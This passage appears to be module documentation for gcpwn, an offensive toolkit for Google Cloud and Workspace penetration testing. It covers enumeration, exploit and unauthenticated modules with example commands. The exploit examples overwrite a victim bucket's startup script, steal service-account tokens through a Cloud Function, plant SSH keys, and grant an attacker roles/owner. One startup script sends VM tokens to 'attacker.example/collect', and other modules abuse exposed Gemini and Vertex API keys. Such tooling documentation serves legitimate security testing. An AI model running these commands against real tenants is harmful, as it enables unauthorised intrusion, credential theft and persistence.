  gcpwn --module enum_cloud_identity --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --groups --memberships --customer-id C0xxxxxxx
  ```

#### `enum_admin_roles`

- **Service Group:** `Google Workspace`
- **What It Does:** Enumerates Google Workspace admin roles (flagging super-admin and system roles) and their role assignments (who holds each role) via the Admin SDK Directory API. This is the highest attack-path-value Workspace data — it reveals super-admins and privileged delegated admins.
- **Key Flags:** component selectors `--roles`/`--assignments` (default: all), tenant scope `--customer-id C...`/`--org-id <numeric>`/`--directory-customer`, `--user-key <email|id>` (filter assignments to one user), `--page-size`, `--impersonate <admin@domain>` (SA domain-wide delegation), `--get`, `-v/--debug`. Run `modules run enum_admin_roles -h` for full options.
- **Example:**
  ```bash
  modules run enum_admin_roles --roles --assignments --customer-id C0xxxxxxx --impersonate admin@example.com
  gcpwn --module enum_admin_roles --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --roles --assignments --customer-id C0xxxxxxx --impersonate admin@example.com
  ```

#### `enum_org_units`

- **Service Group:** `Google Workspace`
- **What It Does:** Enumerates a Workspace tenant's organizational units via the Admin SDK Directory API (`orgunits.list`), mapping the OU tree (paths, parents) that governs where users/devices live and how policies apply. Requires a Workspace admin user or a service account with domain-wide delegation.
- **Key Flags:** `--customer-id C...` (Directory customer ID) or `--org-id <numeric>` to resolve it via Resource Manager; `--directory-customer` (API customer selector, default `my_customer`/resolved); `--type all|children`; `--impersonate admin@domain` (SA domain-wide delegation, or `configs set workspace_admin_subject`); `--get`; `-v/--debug`. Run `modules run enum_org_units -h` for full options.
- **Example:**
  ```bash
  modules run enum_org_units --customer-id C0xxxxxxx --impersonate admin@acme.com
  gcpwn --module enum_org_units --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --customer-id C0xxxxxxx --impersonate admin@acme.com
  ```

#### `enum_domains`

- **Service Group:** `Google Workspace`
- **What It Does:** Enumerates the domains registered to a Workspace tenant via the Admin SDK Directory API (`domains.list`), surfacing primary/verified status — useful for scoping which email domains and identities belong to the target org. Requires a Workspace admin user or a service account with domain-wide delegation.
- **Key Flags:** `--customer-id C...` or `--org-id <numeric>` to resolve `directoryCustomerId` via Resource Manager; `--directory-customer` (default `my_customer`); `--impersonate admin@domain` (SA domain-wide delegation, or `configs set workspace_admin_subject`); `--get`; `-v/--debug`. Run `modules run enum_domains -h` for full options.
- **Example:**
  ```bash
  modules run enum_domains --customer-id C0xxxxxxx --impersonate admin@acme.com
  gcpwn --module enum_domains --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --customer-id C0xxxxxxx --impersonate admin@acme.com
  ```

#### `enum_mobile_devices`

- **Service Group:** `Google Workspace`
- **What It Does:** Enumerates managed mobile devices in a Workspace tenant via the Admin SDK Directory API (`mobiledevices.list`), returning owner email, model, OS, and status — inventory useful for targeting endpoints and identities. Requires a Workspace admin user or a service account with domain-wide delegation.
- **Key Flags:** `--customer-id C...` (required, or `--org-id <numeric>` to resolve it); `--directory-customer` (API selector, default resolved/`my_customer`); `--page-size N`; `--projection FULL|BASIC`; `--order-by`; `--impersonate admin@domain` (SA domain-wide delegation); `--get`; `-v/--debug`. Run `modules run enum_mobile_devices -h` for full options.
- **Example:**
  ```bash
  modules run enum_mobile_devices --customer-id C0xxxxxxx --projection FULL --impersonate admin@acme.com
  gcpwn --module enum_mobile_devices --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --customer-id C0xxxxxxx --projection FULL --impersonate admin@acme.com
  ```

#### `enum_oauth_tokens`

- **Service Group:** `Google Workspace`
- **What It Does:** For each Workspace user (all cached `workspace_users`, or a single `--user-key`), lists the 3rd-party OAuth applications they have authorized via the Admin SDK Directory API — surfacing over-privileged or anomalous app grants and their scope counts as an attack/persistence surface. Requires Workspace admin creds or SA domain-wide delegation.
- **Key Flags:** `--user-key user@domain` (single user; default is all cached `workspace_users`); `--customer-id C...` or `--org-id <numeric>`; `--impersonate admin@domain` (SA domain-wide delegation, or `configs set workspace_admin_subject`); `--get`; `-v/--debug`. Run `modules run enum_oauth_tokens -h` for full options.
- **Example:**
  ```bash
  modules run enum_oauth_tokens --impersonate admin@acme.com
  gcpwn --module enum_oauth_tokens --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --user-key victim@acme.com --impersonate admin@acme.com
  ```
### Exploit Modules


#### `exploit_bucket_upload`

- **Service Group:** `Cloud Storage`
- **What It Does:** Authenticated write-access abuse: uploads a local file, base64 data string, or STDIN to an arbitrary object path in a target bucket (e.g. overwriting a script/config an app later reads). Supports HMAC (SigV4 XML) auth in addition to the session credential.
- **Key Flags:** `--bucket` and `--remote-blob-path` (destination), `--local-blob-path` or `--data-string-base64` (payload source), `--access-id` + `--hmac-secret` (use an HMAC key instead of the session cred), `-v`/`--debug`. Run `modules run exploit_bucket_upload -h` for full options.
- **Example:**
  ```bash
  modules run exploit_bucket_upload --bucket victim-configs --remote-blob-path deploy/startup.sh --local-blob-path ./payload.sh
  gcpwn --module exploit_bucket_upload --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --bucket victim-configs --remote-blob-path deploy/startup.sh --local-blob-path ./payload.sh
  ```

#### `exploit_functions_invoke`

- **Service Group:** `Cloud Functions`
- **What It Does:** Creates/updates and/or invokes a Cloud Function running as an attacker-chosen (or the default editor) service account to exfiltrate that SA's metadata token; with `--assume-creds` it parses the returned token and adds it as a new usable credential in the workspace. Uploads the bundled `codev1v2.zip` payload (entry point `data_exfil`) to an enumerated bucket when no source is given.
- **Key Flags:** `--function-name projects/.../functions/<n>`; `--bucket-src gs://.../x.zip`; `--entry-point`; `--service-account <email>`; version `--v1` / `--v2`; action `--create` / `--update` / `--invoke`; `--assume-creds`. Run `modules run exploit_functions_invoke -h` for full options.
- **Example:**
  ```bash
  modules run exploit_functions_invoke --create --v2 --function-name projects/proj-id/locations/us-central1/functions/pwn --service-account victim-sa@proj-id.iam.gserviceaccount.com --invoke --assume-creds
  gcpwn --module exploit_functions_invoke --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --create --v2 --function-name projects/proj-id/locations/us-central1/functions/pwn --service-account victim-sa@proj-id.iam.gserviceaccount.com --invoke --assume-creds
  ```

#### `exploit_generate_access_token`

- **Service Group:** `IAM`
- **What It Does:** Mints a short-lived OAuth2 access token for a target service account via `iamcredentials.generateAccessToken`, either directly (`iam.serviceAccounts.getAccessToken`) or by walking impersonation/implicit-delegation chains discovered from cached IAM bindings; can then assume the token as a new credential for privilege escalation.
- **Key Flags:** mutually exclusive modes `--target-sa <sa>` (direct token), `--delegation <startSA>` (step-through chain), `--delegation-target <finalSA>` (routes ending at a SA), `--all-delegation` (show every route); `-v/--debug`. With no flag it prompts interactively for a mode. Run `modules run exploit_generate_access_token -h` for full options.
- **Example:**
  ```bash
  modules run exploit_generate_access_token --target-sa projects/proj1/serviceAccounts/app@proj1.iam.gserviceaccount.com
  gcpwn --module exploit_generate_access_token --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --target-sa projects/proj1/serviceAccounts/app@proj1.iam.gserviceaccount.com
  ```

#### `exploit_instance_ssh_keys`

- **Service Group:** `Compute`
- **What It Does:** Adds an attacker SSH public key to Compute metadata to gain SSH access. Project-level metadata grants access to **all** instances in the project; instance-level targets a single VM (subject to OS Login / block-project-keys settings).
- **Key Flags:** `--project-level` or `--instance-level` (placement), `--instance-name` (instance target), `--ssh-key` / `--ssh-key-file` and `--username` (key identity), `--brute` (extra key-path handling), `-v`/`--debug`. Run `modules run exploit_instance_ssh_keys -h` for full options.
- **Example:**
  ```bash
  modules run exploit_instance_ssh_keys --instance-level --instance-name web-1 --ssh-key-file ~/.ssh/id_ed25519.pub --username attacker
  gcpwn --module exploit_instance_ssh_keys --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --instance-level --instance-name web-1 --ssh-key-file ~/.ssh/id_ed25519.pub --username attacker
  ```

#### `exploit_instance_startup_script`

- **Service Group:** `Compute`
- **What It Does:** Creates a new instance, or updates an existing one via a stop/start, with a startup script that exfiltrates the VM's metadata (including the attached service account's access token) to a caller-controlled URL — i.e. code execution as the instance's service account.
- **Key Flags:** `--create-new-instance` or `--update-via-shutdown` (execution path), `--instance-name` (target/new name), `--startup-script-path` and `--external-url` (script + exfil endpoint), `--service-account` / `--no-service-account` (identity to attach), `-v`/`--debug`. Run `modules run exploit_instance_startup_script -h` for full options.
- **Example:**
  ```bash
  modules run exploit_instance_startup_script --update-via-shutdown --instance-name batch-runner --external-url https://attacker.example/collect
  gcpwn --module exploit_instance_startup_script --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --update-via-shutdown --instance-name batch-runner --external-url https://attacker.example/collect
  ```

#### `exploit_service_account_keys`

- **Service Group:** `IAM`
- **What It Does:** Creates, enables, or disables user-managed service account keys via the IAM Admin API — a newly created key (`iam.serviceAccountKeys.create`) yields a durable, offline-usable credential for the target SA that can be immediately assumed for persistence/escalation. Enable/disable can also be used to reactivate or tamper with existing keys.
- **Key Flags:** mode `--create`/`--enable`/`--disable` (mutually exclusive; prompts if omitted); `--sa <projects/<pid>/serviceAccounts/<email>>` (target SA, else prompts from cache); `--sa-key <name>` (key to enable/disable); `--assume` (assume created key credentials); `-v/--debug`. Run `modules run exploit_service_account_keys -h` for full options.
- **Example:**
  ```bash
  modules run exploit_service_account_keys --create --sa projects/proj1/serviceAccounts/app@proj1.iam.gserviceaccount.com --assume
  gcpwn --module exploit_service_account_keys --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --create --sa projects/proj1/serviceAccounts/app@proj1.iam.gserviceaccount.com --assume
  ```

#### `exploit_gcp_setiampolicy`

- **Service Group:** `Everything`
- **What It Does:** Unified `setIamPolicy` exploit that adds a chosen principal at a chosen role to the IAM policy of a target resource (org/folder/project, bucket, function, instance, secret, Cloud Run, Artifact Registry, KMS, Pub/Sub, Service Directory, Cloud Tasks). The core privilege-escalation primitive for granting yourself or a controlled SA elevated access.
- **Key Flags:** `--service <type>` (resource type; interactive prompt if omitted), `--resource <full-name>` or service-specific name flags (e.g. `--bucket`, `--function-name`, `--instance-name`, `--secret-name`, `--cloudrun-service-name`, `--kms-key-name`, `--topic-name`), `--member user:<email>|serviceAccount:<email>`, `--role roles/<x>` or `--default-role`, `--overwrite` (dangerous: may replace whole policy), `-v/--debug`. Run `modules run exploit_gcp_setiampolicy -h` for full options.
- **Example:**
  ```bash
  modules run exploit_gcp_setiampolicy --service project --resource projects/12345 --member user:attacker@example.com --role roles/owner
  gcpwn --module exploit_gcp_setiampolicy --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --service bucket --bucket target-bucket --member serviceAccount:sa1@proj.iam.gserviceaccount.com --default-role
  ```

#### `exploit_storage_hmac`

- **Service Group:** `Cloud Storage`
- **What It Does:** Mints an HMAC key tied to a service account (long-lived S3-style credentials for persistence), then uses it to enumerate/download bucket data through the S3-compatible XML API; can also reuse or toggle the state of an existing HMAC key.
- **Key Flags:** `--buckets` / `--blobs` (enumerate buckets/objects over the XML API), `--access-id` + `--hmac-secret` (operate with an existing HMAC key), `--download` (pull object bytes to loot), `-v`/`--debug`. Run `modules run exploit_storage_hmac -h` for full options.
- **Example:**
  ```bash
  modules run exploit_storage_hmac --buckets --blobs --download
  gcpwn --module exploit_storage_hmac --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --buckets --blobs --download
  ```
### Process Modules


#### `analyze_vulns`

- **Service Group:** `Everything`
- **What It Does:** Placeholder module intended to analyze vulnerabilities from processed IAM bindings; currently a stub that prints "coming soon" and performs no analysis. All flags are reserved for future use.
- **Key Flags:** `-v/--debug`, `--txt`, `--csv`, `--silent`, `--output` (all reserved/no-op today). Run `modules run analyze_vulns -h` for full options.
- **Example:**
  ```bash
  modules run analyze_vulns
  gcpwn --module analyze_vulns --workspace WORKSPACE_NAME --cred CRED_NAME --current-project
  ```

#### `process_gcp_iam_bindings`

- **Service Group:** `Everything`
- **What It Does:** Reports the consolidated per-member (inverted) IAM view — every principal and the roles/assets they hold — from already-enumerated bindings, optionally re-materializing/refreshing them first. Used to review effective access and surface over-privileged principals for attack-path planning.
- **Key Flags:** `--force-refresh-bindings` (re-enumerate IAM bindings before reporting), output selectors `--txt`/`--csv`/`--silent`/`--output <dir>`, `-v/--debug`. Run `modules run process_gcp_iam_bindings -h` for full options.
- **Example:**
  ```bash
  modules run process_gcp_iam_bindings --force-refresh-bindings --output ./iam_report
  gcpwn --module process_gcp_iam_bindings --workspace WORKSPACE_NAME --cred CRED_NAME --current-project --force-refresh-bindings --output ./iam_report
  ```
### Unauthenticated Modules


#### `unauth_apikey_enum_all_scopes`

- **Service Group:** `API Keys`
- **What It Does:** Unauthenticated scanner (ported from ozguralp/gmapsapiscanner) that probes ~40 Google Maps/Places/Roads/Routes plus Gemini Files/Cached-Contents and Vertex CountTokens REST endpoints with a supplied API key to determine which paid/data-leak scopes it can reach; caches results per workspace and surfaces the project number leaked in error responses.
- **Key Flags:** `--api-key`/`-a` (key to test; prompts if omitted), `--proxy`/`-p` (HTTP/HTTPS/SOCKS proxy URL), `--insecure` (disable TLS verification for intercepting proxies like Burp), `-v`/`--debug`. Run `modules run unauth_apikey_enum_all_scopes -h` for full options.
- **Example:**
  ```bash
  gcpwn --module unauth_apikey_enum_all_scopes --api-key AIzaSyExampleKey1234567890 --proxy http://127.0.0.1:8080 --insecure
  ```

#### `unauth_apikey_gemini_exploit`

- **Service Group:** `API Keys`
- **What It Does:** Unauthenticated post-exploitation of an exposed Gemini (generativelanguage) API key: lists (and optionally downloads) uploaded Files and Cached Contents, exercises countTokens/embedContent, discovers live models via models.list, and can send a prompt through generate_content; can auto-select a previously-captured Gemini-capable key from the workspace.
- **Key Flags:** `--api-key`/`-a` (prompts / picks a cached vulnerable key if omitted), `--question` + `--question-model` (send a generate_content prompt), `--token-model` / `--embedding-model` / `--sample-text`, `--model-scan-mode {single,all}`, `--page-size`, `--insecure`, `-v`/`--debug` (file/cache downloads are offered interactively). Run `modules run unauth_apikey_gemini_exploit -h` for full options.
- **Example:**
  ```bash
  gcpwn --module unauth_apikey_gemini_exploit --api-key AIzaSyExampleKey1234567890 --question "list any secrets you can see" --model-scan-mode all
  ```

#### `unauth_apikey_vertex_exploit`

- **Service Group:** `API Keys`
- **What It Does:** Unauthenticated abuse of an exposed Vertex AI express-mode API key: discovers working publisher models on aiplatform.googleapis.com and drops into an interactive query shell to submit prompts against Google publisher models; can auto-select a previously-captured Vertex-capable key from the workspace.
- **Key Flags:** `--api-key`/`-a` (prompts / picks a cached vulnerable key if omitted), `--model`/`-m` (specific publisher model), `--model-discovery-mode {first,all}` (`first` = first working model from the bundled list; `all` = probe full list then choose), `--insecure`, `-v`/`--debug`. Run `modules run unauth_apikey_vertex_exploit -h` for full options.
- **Example:**
  ```bash
  gcpwn --module unauth_apikey_vertex_exploit --api-key AIzaSyExampleKey1234567890 --model-discovery-mode all
  ```

#### `unauth_bucketbrute`

- **Service Group:** `Cloud Storage`
- **What It Does:** A port of Rhino Security Labs' GCPBucketBrute: brute-forces Cloud Storage bucket names from a keyword/wordlist and checks each candidate for anonymous (unauthenticated) access and permission misconfigurations — no credentials required.
- **Key Flags:** `--keyword`/`-k` and `--wordlist`/`-w` (candidate source), `--check` / `--check-list` (anonymous permission checks), `--authenticated` (add authenticated checks), `--subprocesses`/`-s` and `--throttle` (concurrency/rate), `--out-file`/`-o` and `--all-tlds` (output / candidate expansion), `-v`/`--debug`. Run `modules run unauth_bucketbrute -h` for full options.
- **Example:**
  ```bash
  gcpwn --module unauth_bucketbrute --keyword acme --check --subprocesses 10
  ```

#### `unauth_functionbrute`

- **Service Group:** `Cloud Functions`
- **What It Does:** Unauthenticated brute-force of Cloud Functions HTTPS endpoints (`https://<region>-<project>.cloudfunctions.net/...`) across known v1/v2 regions and a name permutation wordlist, checking each for anonymous/external reachability. Finds publicly invokable functions with no credentials.
- **Key Flags:** `--region <region>` (limit to one region, else all known); target selection `--check <name>` (repeatable) | `--check-list <file>` | `-w/--wordlist <file>`; `-s/--subprocesses N` (default 5); `-v/--debug`. Run `modules run unauth_functionbrute -h` for full options.
- **Example:**
  ```bash
  gcpwn --module unauth_functionbrute --region us-central1 -w wordlist.txt -s 10
  ```

## Typical Run Flow

```bash
modules run enum_all --iam
modules run enum_gcp_policy_bindings --ensure-tree
modules run process_gcp_iam_bindings
modules run process_og_gcpwn_data --expand-inherited --reset --out ./gcpwn_output/opengraph
```
